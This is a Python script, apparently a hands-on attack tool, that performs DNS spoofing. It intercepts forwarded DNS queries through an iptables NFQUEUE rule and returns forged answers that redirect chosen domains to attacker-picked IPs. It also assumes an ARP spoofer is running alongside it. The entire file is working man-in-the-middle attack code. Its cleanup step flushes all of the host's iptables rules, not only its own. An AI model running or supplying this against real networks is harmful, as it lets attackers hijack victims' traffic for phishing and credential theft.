#!/usr/bin/env python3

import sys
import scapy.all as sc
from scapy.layers.dns import DNS, DNSRR, DNSQR
import argparse
import os
import netfilterqueue

def load_spoof_list(config_file):
    spoof_map = {}
    try:
        with open(config_file, 'r') as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    parts = line.split()
                    if len(parts) == 2:
                        domain = parts[0]
                        ip = parts[1]
                        spoof_map[domain + "."] = ip
        print(f"Loaded {len(spoof_map)} domains to spoof:")
        for d, ip in spoof_map.items():
            print(f"    {d} -> {ip}")
        return spoof_map
    except FileNotFoundError:
        print(f"Error: Config file '{config_file}' not found.")
        exit(1)

def process_packet(packet, spoof_map):
    scapy_packet = sc.IP(packet.get_payload())
    if scapy_packet.haslayer(DNS) and scapy_packet.haslayer(DNSQR):
        if scapy_packet[DNS].qr == 0:
            try:
                query_name = scapy_packet[DNSQR].qname.decode('utf-8')

                if query_name in spoof_map:
                    print(f"Intercepted DNS query for: {query_name}")
                    spoof_ip = spoof_map[query_name]

                    dns_answer = DNSRR(
                        rrname=query_name,
                        type="A",
                        rclass="IN",
                        ttl=60,
                        rdata=spoof_ip
                    )
                    spoof_response = sc.IP(dst=scapy_packet[sc.IP].src, src=scapy_packet[sc.IP].dst) / \
                                     sc.UDP(dport=scapy_packet[sc.UDP].sport, sport=53) / \
                                     DNS(
                                         id=scapy_packet[DNS].id,
                                         qr=1,
                                         aa=1,
                                         qd=scapy_packet[DNS].qd,
                                         an=dns_answer,
                                         ancount=1
                                     )
                    print(f"Spoofing response: {query_name} -> {spoof_ip}")
                    sc.send(spoof_response, verbose=0)
                    packet.drop()
                    return

            except Exception as e:
                print(f"Error processing packet: {e}")
                pass

    packet.accept()

def main():
    parser = argparse.ArgumentParser(description="DNS Spoofing Tool")
    parser.add_argument("-c", "--config", required=True, help="Config file for domains to spoof")
    parser.add_argument("-a", "--attacker_ip", required=True, help="The attacker's IP (to redirect to)")
    args = parser.parse_args()

    spoof_map = load_spoof_list(args.config)
    print("Setting up iptables queue...")
    os.system("iptables -I FORWARD -p udp --dport 53 -j NFQUEUE --queue-num 0")

    queue = netfilterqueue.NetfilterQueue()

    try:
        queue.bind(0, lambda pkt: process_packet(pkt, spoof_map))
        print("Waiting for DNS packets. (Make sure ARP spoofer is running!)")
        queue.run()
    except KeyboardInterrupt:
        print("\nDetected CTRL+C ... Flushing iptables ...")
    except Exception as e:
        print(f"An error occurred: {e}")
    finally:
        os.system("iptables --flush")
        print("Iptables flushed. Exiting.")

if __name__ == "__main__":
    if os.geteuid() != 0:
        print("This script must be run as root.")
        sys.exit(1)

    main()
